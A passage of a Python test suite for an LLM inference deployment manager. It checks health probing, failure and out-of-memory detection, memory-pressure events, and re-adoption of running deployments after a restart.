def test_health_path_omitted_is_pixel_identical_to_before(tmp_path):
    """The regression net: every runtime's real `health_path` is `"/health"`
    today, so passing nothing -- what every caller did before this existed --
    must still try exactly `/health` once, not `/health` twice."""
    from backend.models.deploy.health import probe as real_probe

    server, seen = _health_server("/health")
    try:
        url = "http://127.0.0.1:%d/v1" % server.server_port
        healthy, _ = real_probe(url, timeout=2.0)
        assert healthy is True
        assert seen == ["/health"]
    finally:
        server.shutdown()


def test_health_path_equal_to_the_default_is_not_tried_twice(tmp_path):
    """Passing `health_path="/health"` explicitly -- what every runtime's
    spec actually holds today -- must not double the round trip either."""
    from backend.models.deploy.health import probe as real_probe

    server, seen = _health_server("/health")
    try:
        url = "http://127.0.0.1:%d/v1" % server.server_port
        healthy, _ = real_probe(url, timeout=2.0, health_path="/health")
        assert healthy is True
        assert seen == ["/health"]
    finally:
        server.shutdown()


def test_the_manager_threads_the_runtimes_own_health_path_through(tmp_path):
    """End to end: the wiring is live, not cosmetic. A `probe_fn` that
    records its kwargs sees sglang's real `health_path` -- and, monkeypatched
    to something else, sees THAT instead, proving the manager reads the spec
    rather than a remembered constant."""
    from backend.models.Drate_infrince import flags as flags_module

    calls: list[dict] = []

    def recording_probe(backend_url, *, timeout=3.0, expect_model=None, health_path=None):
        calls.append({"health_path": health_path})
        return True, None

    manager = make_manager(tmp_path, probe=recording_probe)
    try:
        dep = manager.launch(
            fx.AUDIO8_TTS_0_6B, fx.single_node_plan(fx.SPARK_01.node_id), fx.fits(),
            "sglang", 4096, 1,
        )
        assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)
        assert calls and calls[-1]["health_path"] == "/health"

        # A hypothetical future sglang spec with a different endpoint reaches
        # the probe too -- this is the line that proves it is read live.
        calls.clear()
        original = flags_module.ENGINES["sglang"].health_path
        object.__setattr__(flags_module.ENGINES["sglang"], "health_path", "/sglang-health")
        try:
            manager.tick()
            assert wait_for(lambda: calls)
            assert calls[-1]["health_path"] == "/sglang-health"
        finally:
            object.__setattr__(flags_module.ENGINES["sglang"], "health_path", original)
    finally:
        manager.close()


def test_an_older_probe_fn_without_health_path_still_works(tmp_path):
    """The duck-typing guard: a `probe_fn` written before this kwarg existed
    -- most of this file's fakes and lambdas -- must not see it at all, or
    every one of them would start raising a TypeError."""

    def old_style_probe(backend_url, timeout=3.0, expect_model=None):
        return True, None

    manager = make_manager(tmp_path, probe=old_style_probe)
    try:
        dep = manager.launch(
            fx.AUDIO8_TTS_0_6B, fx.single_node_plan(fx.SPARK_01.node_id), fx.fits(),
            "sglang", 4096, 1,
        )
        assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)
    finally:
        manager.close()


# ==========================================================================
# Acceptance: killing a backend moves the deployment to FAILED within 15
# seconds with a useful last_error.
# ==========================================================================


def test_killing_a_backend_fails_the_deployment_with_a_useful_error(tmp_path):
    probe = FakeProbe()
    manager = make_manager(tmp_path, probe=probe, poll_interval_s=0.01)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)

    manager.adapter.log_tail = "ERROR ... torch.OutOfMemoryError: CUDA out of memory."
    probe.kill(deployment.backend_url)

    # Two consecutive misses is the threshold; at the real 5s poll that is
    # inside the 15 second bar.
    manager.tick()
    assert manager.get(deployment.deployment_id).state is S.READY
    manager.tick()

    live = manager.get(deployment.deployment_id)
    assert live.state is S.FAILED
    assert "stopped answering" in live.last_error
    assert live.backend_url in live.last_error

    lost = drain(manager.bus, ev.BACKEND_LOST)
    assert lost and lost[0]["deployment_id"] == deployment.deployment_id
    manager.close()


def test_death_within_the_fifteen_second_bar():
    """At the shipped poll interval, threshold misses land inside 15s.

    This is necessary but not sufficient: it assumes an instant probe. See
    test_hanging_health_endpoint_still_fails_within_fifteen_seconds below for
    the M-15 case this arithmetic alone does not cover.
    """
    from backend.models.deploy.manager import HEALTH_FAIL_THRESHOLD, POLL_INTERVAL_S

    assert POLL_INTERVAL_S * HEALTH_FAIL_THRESHOLD <= 15.0


def _start_hanging_server():
    """A real listening socket that accepts a TCP connection and then never
    writes a response, so a client using the real health.probe() genuinely
    blocks until *its own* timeout expires -- deliberately not a fake that
    resolves instantly, or a test built on it would not distinguish the fix
    from the bug. Returns (hang_port, stop_event, acceptor_thread); the
    caller must set() the event and join() the thread when done.
    """
    import socket as _socket
    import threading as _t

    server = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)
    server.bind(("127.0.0.1", 0))
    server.listen(64)
    hang_port = server.getsockname()[1]
    stop_accepting = _t.Event()

    def accept_and_hang():
        while not stop_accepting.is_set():
            server.settimeout(0.1)
            try:
                conn, _ = server.accept()
            except OSError:
                continue
            conn.settimeout(60.0)  # hold it open; never write a response

    acceptor = _t.Thread(target=accept_and_hang, daemon=True)
    acceptor.start()
    return hang_port, stop_accepting, acceptor, server


def test_hanging_health_endpoint_still_fails_within_fifteen_seconds(tmp_path):
    """M-15: a HANGING health endpoint (not a fast refusal) costs up to
    ~6s per probe at the default per-path timeout -- two consecutive misses
    would then run ~22s worst case, blowing the 15s acceptance bar even
    though test_death_within_the_fifteen_second_bar's arithmetic looks fine.
    The manager must derive a tighter per-path probe timeout from the poll
    cycle so the wall-clock bound holds even when every probe hangs.

    The clock starts *before* the leading poll interval the real watch loop
    always pays first -- _watch_loop ticks, then waits poll_interval_s, then
    ticks again, so the true worst case (from the instant a healthy backend
    goes silent) is poll_interval_s + probe_time, twice, not just the second
    half of that. Starting the clock only at the first tick call understates
    the real bound by one full poll_interval_s.
    """
    hang_port, stop_accepting, acceptor, server = _start_hanging_server()
    from backend.models.deploy.health import probe as real_probe

    hanging = {"on": False}

    def probe_fn(backend_url, timeout=3.0, expect_model=None, api_key=None):
        if not hanging["on"]:
            return True, None
        # Real socket connect + read against the hanging server above,
        # bounded only by *timeout* -- exercises the same code path
        # health.probe() uses, with the manager's derived timeout forwarded.
        return real_probe("http://127.0.0.1:%d/v1" % hang_port, timeout=timeout)

    try:
        manager = make_manager(tmp_path, probe=probe_fn)
        deployment = manager.launch(
            fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256
        )
        assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)

        hanging["on"] = True
        start = time.monotonic()
        time.sleep(manager.poll_interval_s)  # the leading wait _watch_loop always pays
        manager.tick()
        assert manager.get(deployment.deployment_id).state is S.READY  # one miss so far
        time.sleep(manager.poll_interval_s)
        manager.tick()
        elapsed = time.monotonic() - start

        live = manager.get(deployment.deployment_id)
        assert live.state is S.FAILED, live.last_error
        assert elapsed <= 15.0, "hanging probe blew the 15s death bound: %.1fs" % elapsed
        manager.close()
    finally:
        stop_accepting.set()
        acceptor.join(timeout=2.0)
        server.close()


def test_hanging_health_endpoints_still_fail_within_fifteen_seconds_at_scale(tmp_path):
    """M-15, the compounding half the single-deployment test above cannot
    exercise: an earlier fix derived the per-path timeout as
    budget_per_tick / watched_count / len(HEALTH_PATHS), floored by
    MIN_PROBE_TIMEOUT_S. Past watched_count = budget_per_tick /
    MIN_PROBE_TIMEOUT_S (6, at the shipped constants) the floor won and the
    *serial* total across all watched deployments grew unboundedly with
    watched_count instead of staying flat -- 16s at 6 deployments, 30s at
    20, worse than the ~22s the original bug produced. tick() must probe
    every deployment's backend concurrently so the wall-clock cost of a tick
    stays roughly constant as watched_count grows past that point. Eight
    deployments, all hanging on the same real socket at once, is comfortably
    past the n=6 threshold where the old arithmetic broke.
    """
    hang_port, stop_accepting, acceptor, server = _start_hanging_server()
    from backend.models.deploy.health import probe as real_probe

    hanging = {"on": False}

    def probe_fn(backend_url, timeout=3.0, expect_model=None, api_key=None):
        if not hanging["on"]:
            return True, None
        return real_probe("http://127.0.0.1:%d/v1" % hang_port, timeout=timeout)

    try:
        manager = make_manager(tmp_path, probe=probe_fn)
        # Eight distinct models, not one model under eight names: a node runs
        # one copy of a model, and the point here is eight *watched* backends
        # rather than eight copies of anything.
        deployments = [
            manager.launch(
                dataclasses.replace(
                    fx.GPT_OSS_120B, model_id="openai/gpt-oss-120b-%d" % i
                ),
                fx.pp2_plan(), fx.fits(), "vllm", 65536, 256,
                served_name="model-%d" % i,
            )
            for i in range(8)
        ]
        for d in deployments:
            assert wait_for(
                lambda d=d: manager.get(d.deployment_id).state is S.READY
            )

        hanging["on"] = True
        start = time.monotonic()
        time.sleep(manager.poll_interval_s)  # the leading wait _watch_loop always pays
        manager.tick()
        for d in deployments:
            assert manager.get(d.deployment_id).state is S.READY  # one miss so far
        time.sleep(manager.poll_interval_s)
        manager.tick()
        elapsed = time.monotonic() - start

        for d in deployments:
            live = manager.get(d.deployment_id)
            assert live.state is S.FAILED, live.last_error
        assert elapsed <= 15.0, (
            "hanging probes across 8 watched deployments blew the 15s "
            "death bound: %.1fs" % elapsed
        )
        manager.close()
    finally:
        stop_accepting.set()
        acceptor.join(timeout=2.0)
        server.close()


def test_backend_dying_during_startup_fails_the_launch(tmp_path):
    probe = FakeProbe(healthy_by_default=False)
    manager = make_manager(tmp_path, probe=probe)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    # The container disappears while the model is still loading.
    assert wait_for(lambda: manager.adapter.running)
    manager.adapter.running.clear()

    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.FAILED)
    assert "exited during startup" in manager.get(deployment.deployment_id).last_error
    manager.close()


def test_an_unanswerable_liveness_check_does_not_instantly_fail_a_launch(tmp_path):
    """M-16: `is_running` answering None (a node that cannot be asked) must
    not be read as "not running" -- that would kill a launch that may still
    be loading, exactly like test_backend_dying_during_startup_fails_the_launch
    above but for a host that never actually died.
    """
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    adapter = FakeLauncher(registry)
    probe = FakeProbe(healthy_by_default=False)  # backend not answering yet
    manager = DeploymentManager(
        adapter, registry, state_dir=tmp_path, probe_fn=probe,
        autostart=False, ready_poll_interval_s=0.01, ready_timeout_s=5.0,
    )
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.adapter.running)
    workload_id = next(iter(adapter.running))
    adapter.unknown.add(workload_id)  # the node cannot be asked about it now

    # Several ready-poll cycles all coming back "unknown": still LAUNCHING.
    time.sleep(0.05)
    assert manager.get(deployment.deployment_id).state is S.LAUNCHING

    # The host answers again and the backend finishes loading: it recovers,
    # proving the waiter kept going rather than having declared it dead.
    adapter.unknown.discard(workload_id)
    probe.healthy_by_default = True
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)
    manager.close()


def test_launch_failure_preserves_the_launchers_raw_output(tmp_path):
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    adapter = FakeLauncher(
        registry,
        fail_with=LaunchError(
            "spark-01: refused rank 0: no such image",
            raw="docker: Error response from daemon\nsomething unparseable happened\n",
        ),
    )
    manager = DeploymentManager(
        adapter, registry, state_dir=tmp_path, probe_fn=FakeProbe(), autostart=False
    )
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.FAILED)
    error = manager.get(deployment.deployment_id).last_error
    assert "refused rank 0" in error
    assert "something unparseable happened" in error
    manager.close()


def test_oom_signature_detection():
    assert is_oom("torch.OutOfMemoryError: CUDA out of memory. Tried to allocate")
    assert is_oom("Memory cgroup out of memory: Killed process 1234 (python)")
    assert is_oom("No available memory for the cache blocks")
    assert not is_oom("ValueError: unsupported dtype")


# ==========================================================================
# The calibration event: an OOM despite passing the fit gate.
# ==========================================================================


def test_oom_after_passing_the_fit_gate_emits_the_full_breakdown(tmp_path):
    """The most valuable telemetry the system produces. Agent D's estimate
    was low; the event carries the prediction next to the actual failure."""
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    adapter = FakeLauncher(
        registry,
        fail_with=LaunchError(
            "spark-01: refused rank 0: the engine exited 1",
            raw="torch.OutOfMemoryError: CUDA out of memory.",
            oom=True,
        ),
    )
    manager = DeploymentManager(
        adapter, registry, state_dir=tmp_path, probe_fn=FakeProbe(), autostart=False
    )
    fit = fx.fits()
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fit, "vllm", 65536, 256)
    assert wait_for(lambda: drain(manager.bus, ev.FIT_MISS))

    miss = drain(manager.bus, ev.FIT_MISS)[0]
    assert miss["deployment_id"] == deployment.deployment_id
    assert miss["predicted_verdict"] == fit.verdict.value
    assert miss["predicted_reason"] == fit.reason
    assert miss["predicted_total"] == fit.breakdown.total
    assert miss["usable_per_node"] == fit.usable_per_node
    assert miss["predicted_breakdown"]["weights"] == fit.breakdown.weights
    assert miss["predicted_breakdown"]["kv_cache"] == fit.breakdown.kv_cache
    assert "out of memory" in miss["actual_error"].lower()
    assert miss["plan"]["pipeline_parallel"] == 2
    assert miss["context_length"] == 65536
    manager.close()


# ==========================================================================
# Acceptance: crossing 95 percent memory emits a critical event that Agent G
# receives. And we shed, we do not kill.
# ==========================================================================


def test_ninety_percent_warns_and_degrades(tmp_path):
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    manager = make_manager(tmp_path, registry=registry)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)

    registry.set_memory_pct("spark-02", 92.0)
    manager.tick()

    assert manager.get(deployment.deployment_id).state is S.DEGRADED
    warnings = drain(manager.bus, ev.MEMORY_WARNING)
    assert warnings and warnings[0]["node_id"] == "spark-02"
    assert warnings[0]["severity"] == "warning"
    # DEGRADED still serves. Agent G keeps routing; it decides admission.
    assert warnings[0]["admitting"] is True
    manager.close()


def test_a_discrete_card_is_watched_at_its_own_lines_and_says_which(tmp_path):
    """A card planned to 98% is not degraded at 98.3% of its own total, warns
    at 99.2%, and the event carries the line that tripped -- not the 90% a
    Spark warns at."""
    registry = FakeRegistry(fx.WS_3090)
    manager = make_manager(tmp_path, registry=registry)
    deployment = manager.launch(
        fx.GPT_OSS_120B, fx.single_node_plan("ws-3090"), fx.fits(), "vllm", 8192, 4)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)
    node = registry._nodes["ws-3090"]
    node.memory_total = node.profile.total_memory

    node.memory_used = int(node.memory_total * 0.983)
    manager.tick()
    assert manager.get(deployment.deployment_id).state is S.READY
    assert not drain(manager.bus, ev.MEMORY_WARNING)

    node.memory_used = int(node.memory_total * 0.992)
    manager.tick()
    warnings = drain(manager.bus, ev.MEMORY_WARNING)
    assert warnings and warnings[0]["threshold_pct"] == pytest.approx(99.0)
    manager.close()


def test_ninety_five_percent_emits_critical_and_stops_admission(tmp_path):
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    manager = make_manager(tmp_path, registry=registry)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)

    registry.set_memory_pct("spark-01", 96.5)
    manager.tick()

    critical = drain(manager.bus, ev.MEMORY_CRITICAL)
    assert len(critical) == 1
    assert critical[0]["deployment_id"] == deployment.deployment_id
    assert critical[0]["node_id"] == "spark-01"
    assert critical[0]["severity"] == "critical"
    # This is the field Agent G reads to stop admitting.
    assert critical[0]["admitting"] is False
    assert critical[0]["memory_used_pct"] == pytest.approx(96.5, abs=0.2)

    # Shed, never kill. The workload is untouched.
    assert manager.adapter.stops == []
    assert manager.adapter.running
    assert manager.get(deployment.deployment_id).state is S.DEGRADED
    manager.close()


def test_critical_event_reaches_an_async_subscriber(tmp_path):
    """Agent G consumes this over `async for e in manager.events()`."""
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    manager = make_manager(tmp_path, registry=registry)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)

    async def consume():
        received: list[dict] = []

        async def reader():
            async for event in manager.events():
                received.append(event)
                if event["type"] == ev.MEMORY_CRITICAL:
                    return

        task = asyncio.create_task(reader())
        await asyncio.sleep(0.05)  # let the subscription register
        registry.set_memory_pct("spark-01", 97.0)
        await asyncio.to_thread(manager.tick)
        await asyncio.wait_for(task, timeout=5.0)
        return received

    received = asyncio.run(consume())
    critical = [e for e in received if e["type"] == ev.MEMORY_CRITICAL]
    assert critical and critical[0]["admitting"] is False
    manager.close()


def test_pressure_clearing_returns_to_ready(tmp_path):
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    manager = make_manager(tmp_path, registry=registry)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)

    registry.set_memory_pct("spark-01", 96.0)
    manager.tick()
    assert manager.get(deployment.deployment_id).state is S.DEGRADED

    registry.set_memory_pct("spark-01", 40.0)
    manager.tick()
    assert manager.get(deployment.deployment_id).state is S.READY
    cleared = drain(manager.bus, ev.MEMORY_CLEARED)
    assert cleared and cleared[0]["admitting"] is True
    manager.close()


def test_an_unhealthy_node_degrades_the_deployment(tmp_path):
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    manager = make_manager(tmp_path, registry=registry)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)

    registry.set_healthy("spark-02", False)
    manager.tick()
    assert manager.get(deployment.deployment_id).state is S.DEGRADED
    assert drain(manager.bus, ev.NODE_UNHEALTHY)

    registry.set_healthy("spark-02", True)
    manager.tick()
    assert manager.get(deployment.deployment_id).state is S.READY
    manager.close()


def test_memory_events_fire_on_change_not_every_tick(tmp_path):
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    manager = make_manager(tmp_path, registry=registry)
    deployment = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(deployment.deployment_id).state is S.READY)

    registry.set_memory_pct("spark-01", 96.0)
    for _ in range(5):
        manager.tick()
    assert len(drain(manager.bus, ev.MEMORY_CRITICAL)) == 1
    manager.close()


def test_thresholds_are_the_documented_ones():
    assert ev.MEMORY_WARN_FRACTION == 0.90
    assert ev.MEMORY_CRITICAL_FRACTION == 0.95


# ==========================================================================
# Acceptance: restarting the control plane re-adopts a still-running
# deployment rather than orphaning or duplicating it.
# ==========================================================================


def test_a_launch_with_no_handle_yet_is_unknown_not_dead(tmp_path):
    """A restart during the first seconds of a launch must not retire it.

    Observed on the live coordinator. A launch was seconds old -- the launcher
    busy on the nodes, no workload id recorded yet -- when the control plane was restarted.
    `_evidence` read the missing workload id as `False` ("definitely not
    running") rather than as `None` ("could not ask"), took the FAILED branch,
    and reported:

        launch did not survive the control plane restart

    while the engine was alive and still loading its weights. The
    record was then terminal, so nothing would ever stop it: an orphan holding
    GPU memory, on a machine whose aggregate memory reads N/A and where only
    per-process accounting shows it at all.

    `Launcher.is_running` is explicitly three-valued about exactly this
    -- "None is absence of evidence, not evidence of death" -- and the youngest
    record is the one most likely to still be starting, not the least.
    """
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    first = make_manager(tmp_path, registry=registry)
    deployment = first.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: first.get(deployment.deployment_id).state is S.READY)
    first.close()

    # Rewind that record to how it looks in the first seconds of a launch:
    # LAUNCHING, no backend url, and no workload id in the handle.
    # DeploymentStore writes one file per deployment under state_dir/deployments.
    state_file = tmp_path / "deployments" / ("%s.json" % deployment.deployment_id)
    body = json.loads(state_file.read_text())
    body["deployment"]["state"] = "launching"
    body["deployment"]["backend_url"] = None
    body.get("handle", {}).pop("workload_id", None)
    state_file.write_text(json.dumps(body))

    adapter = FakeLauncher(registry)
    adapter.running = set()  # the nodes know nothing about it -- there is no id to ask about
    second = DeploymentManager(
        adapter, registry, state_dir=tmp_path, probe_fn=FakeProbe(healthy_by_default=False),
        autostart=False,
    )
    second.reconcile()

    readopted = second.get(deployment.deployment_id)
    assert readopted.state is S.LAUNCHING, (
        "a launch with no handle yet was retired as FAILED; absence of a cluster "
        "id is absence of evidence, and the process may still be starting"
    )
    assert readopted.last_error != "launch did not survive the control plane restart"


def test_restart_readopts_a_running_deployment(tmp_path):
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    first = make_manager(tmp_path, registry=registry)
    deployment = first.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: first.get(deployment.deployment_id).state is S.READY)
    live_clusters = set(first.adapter.running)
    first.close()

    # New process. Same volume, same still-running backend.
    adapter = FakeLauncher(registry)
    adapter.running = live_clusters
    second = DeploymentManager(
        adapter, registry, state_dir=tmp_path, probe_fn=FakeProbe(), autostart=False
    )
    adopted = second.reconcile()

    assert [d.deployment_id for d in adopted] == [deployment.deployment_id]
    readopted = second.get(deployment.deployment_id)
    assert readopted.state is S.READY
    assert readopted.backend_url == deployment.backend_url
    assert readopted.plan.pipeline_parallel == 2
    assert readopted.fit.reason == deployment.fit.reason
    assert readopted.shape.model_id == fx.GPT_OSS_120B.model_id
    # Adopted, not relaunched.
    assert adapter.launches == []
    assert len(second.list()) == 1
    second.close()


def test_restart_retires_a_deployment_whose_backend_is_gone(tmp_path):
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    first = make_manager(tmp_path, registry=registry)
    deployment = first.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: first.get(deployment.deployment_id).state is S.READY)
    first.close()

    adapter = FakeLauncher(registry)  # nothing running
    second = DeploymentManager(
        adapter, registry, state_dir=tmp_path,
        probe_fn=FakeProbe(healthy_by_default=False), autostart=False,
    )
    adopted = second.reconcile()

    assert adopted == []
    retired = second.get(deployment.deployment_id)
    assert retired.state is S.STOPPED
    assert "gone" in retired.last_error
    second.close()


def test_restart_adopts_a_deployment_that_is_still_loading(tmp_path):
    """Container up, backend silent: it is mid-load, not dead. Adopt it as
    LAUNCHING so the gateway does not route to it, and finish waiting."""
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    first = make_manager(tmp_path, registry=registry)
    deployment = first.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: first.get(deployment.deployment_id).state is S.READY)
    live = set(first.adapter.running)
    first.close()

    adapter = FakeLauncher(registry)
    adapter.running = live
    probe = FakeProbe(healthy_by_default=False)
    second = DeploymentManager(
        adapter, registry, state_dir=tmp_path, probe_fn=probe,
        autostart=False, ready_poll_interval_s=0.01, ready_timeout_s=5.0,
    )
    adopted = second.reconcile()
    assert [d.state for d in adopted] == [S.LAUNCHING]

    probe.healthy_by_default = True  # the model finishes loading
    assert wait_for(lambda: second.get(deployment.deployment_id).state is S.READY)
    assert adapter.launches == []
    second.close()


def test_reconcile_does_not_retire_a_deployment_whose_node_cannot_be_asked(tmp_path):
    """M-16: `is_running` answering None on restart is 'the node agents could
    not 'the workload is gone'. Collapsing that TIMEOUT into `running: False`
    used to make reconcile() retire a deployment that might still be alive
    on a wedged host -- it must instead adopt it as LAUNCHING, the same
    conservative outcome as backend-silent-but-container-up above."""
    registry = FakeRegistry(fx.SPARK_01, fx.SPARK_02)
    first = make_manager(tmp_path, registry=registry)
    deployment = first.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: first.get(deployment.deployment_id).state is S.READY)
    live = set(first.adapter.running)
    first.close()

    adapter = FakeLauncher(registry)
    adapter.running = set()  # no node confirms a live container either
    adapter.unknown = set(live)  # ...because the node cannot be asked
    probe = FakeProbe(healthy_by_default=False)  # backend not answering either
    second = DeploymentManager(
        adapter, registry, state_dir=tmp_path, probe_fn=probe,
        autostart=False, ready_poll_interval_s=0.01, ready_timeout_s=5.0,
    )
    adopted = second.reconcile()

    assert [d.state for d in adopted] == [S.LAUNCHING]
    assert "could not confirm" in second.get(deployment.deployment_id).last_error

    probe.healthy_by_default = True  # the host answers again, model is up
    assert wait_for(lambda: second.get(deployment.deployment_id).state is S.READY)
    second.close()


# ==========================================================================
# The launcher's handle, the preview, the schema-3 cutover, the post-mortem,
# and one launch through the real Launcher against scripted node agents.
# ==========================================================================


def test_the_handle_written_after_launch_is_the_launchers(tmp_path):
    manager = make_manager(tmp_path)
    dep = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)

    handle = manager._records[dep.deployment_id].handle
    assert re.fullmatch(r"dw-[0-9a-f]{12}", handle["workload_id"])
    assert [r["rank"] for r in handle["ranks"]] == [0, 1]
    assert handle["ranks"][1]["host"] == fx.SPARK_02.address
    assert handle["image_id"] == "sha256:fake"
    assert handle["engine_version"] == "unpinned"
    assert handle["hosts"] == [fx.SPARK_01.address, fx.SPARK_02.address]
    assert manager.get(dep.deployment_id).image_id == "sha256:fake"
    # The record on disk carries the same handle, so a restart has it.
    (restored, saved), = DeploymentStore(tmp_path / "deployments").load_all()
    assert saved["workload_id"] == handle["workload_id"]
    # Only the fields an outside caller can act on -- never the runtime key.
    row = manager.handles()[dep.deployment_id]
    assert set(row) == {"workload_id", "port", "hosts", "engine_version"}
    assert row["workload_id"] == handle["workload_id"] and row["port"] == handle["port"]
    manager.close()


def test_preview_launch_names_the_env_and_never_shows_a_value(tmp_path, monkeypatch):
    from backend.models.Drate_infrince.engines import RUNTIME_CACHE_DIR

    monkeypatch.delenv("DERATE_NCCL_ENV", raising=False)
    manager = make_manager(tmp_path)
    preview = manager.preview_launch(
        fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256
    )
    assert set(preview) == {
        "argv", "env_names", "image", "gpu_memory_utilization", "kv_cache_memory_bytes",
        "nccl_env", "notes",
    }
    assert preview["argv"][:2] == ["vllm", "serve"]
    assert "--pipeline-parallel-size" in preview["argv"]
    assert preview["image"] == ENGINES["vllm"].default_image
    # Names only: the compile cache is in the env, its path is not in the answer.
    assert "VLLM_CACHE_ROOT" in preview["env_names"]
    assert RUNTIME_CACHE_DIR not in json.dumps(preview)
    # And no key: one is minted at launch, never for a preview.
    assert "VLLM_API_KEY" not in preview["env_names"]
    assert manager.adapter.starts == [] and manager.list() == []
    manager.close()


def test_a_schema_3_record_reconciles_to_failed_without_asking_the_launcher(tmp_path):
    """A record sparkrun launched: derate's launcher cannot reach it, so the
    record says what it was and what to run, and no node is asked."""
    store = DeploymentStore(tmp_path / "deployments")
    old = Deployment(
        "d-old", "gpt-oss-120b", fx.GPT_OSS_120B, fx.single_node_plan(), fx.fits(), "vllm",
        S.READY, "http://192.168.11.13:8100/v1", 4096, 8, 1.0, None,
    )
    store.save(old, dict(cluster_id="sparkrun_648b629fb11e", hosts=["192.168.11.13"], port=8100))

    manager = make_manager(tmp_path, probe=FakeProbe(healthy_by_default=False))
    asked: list[str] = []
    manager.adapter.is_running = lambda wid, **kw: asked.append(wid)
    assert manager.reconcile() == []

    retired = manager.get("d-old")
    assert retired.state is S.FAILED
    assert "launched by sparkrun before derate's own launcher; derate cannot stop it." in retired.last_error
    assert "On 192.168.11.13 run: docker rm -f sparkrun_648b629fb11e_solo" in retired.last_error
    assert asked == [] and manager.adapter.stops == []
    manager.close()


def test_the_post_mortem_writes_every_rank_under_its_own_heading(tmp_path):
    from backend.models.deploy.progress import BACKEND_LOG_MARK

    manager = make_manager(tmp_path)
    manager.adapter.post_mortems = {0: "head died", 1: "worker died"}
    dep = manager.launch(fx.GPT_OSS_120B, fx.pp2_plan(), fx.fits(), "vllm", 65536, 256)
    assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY)

    record = manager._records[dep.deployment_id]
    manager._post_mortem(record)
    assert record.deployment.last_error.endswith(
        BACKEND_LOG_MARK + "head died\n--- rank 1 on %s ---\nworker died" % fx.SPARK_02.address
    )
    manager.close()


def test_a_launch_through_the_real_launcher_against_scripted_agents(tmp_path):
    """End to end: the manager, the real `Launcher`, and node agents that
    answer from a script. The node picks the port, the start posted to it is
    the wire shape, the record keeps its handle, and a stop is a DELETE."""
    registry = _ScriptedRegistry(fx.SPARK_01)
    agent = FakeAgentClient(registry)
    agent.script["GET spark-01 /agent/ports/free"] = (200, {"port": 8107})
    probe = FakeProbe(healthy_by_default=False)
    manager = DeploymentManager(
        Launcher(registry, agent=agent), registry, state_dir=tmp_path, probe_fn=probe,
        autostart=False, ready_poll_interval_s=0.01, ready_timeout_s=5.0,
        stop_confirm_timeout_s=1.0,
    )
    try:
        dep = manager.launch(fx.GPT_OSS_120B, fx.single_node_plan(), fx.fits(), "vllm", 4096, 8)
        # The buffer while launching: the launcher's lines and the followed log.
        assert wait_for(lambda: manager.log_tail(dep.deployment_id)["source"] == "buffer")
        probe.healthy_by_default = True
        assert wait_for(lambda: manager.get(dep.deployment_id).state is S.READY), (
            manager.get(dep.deployment_id).last_error
        )

        posted = agent.of("POST", r"^/agent/workloads$")
        assert len(posted) == 1
        start = WorkloadStart.from_dict(posted[0][3])
        assert start.rank == 0 and start.port == 8107
        handle = manager._records[dep.deployment_id].handle
        assert handle["workload_id"] == start.workload_id
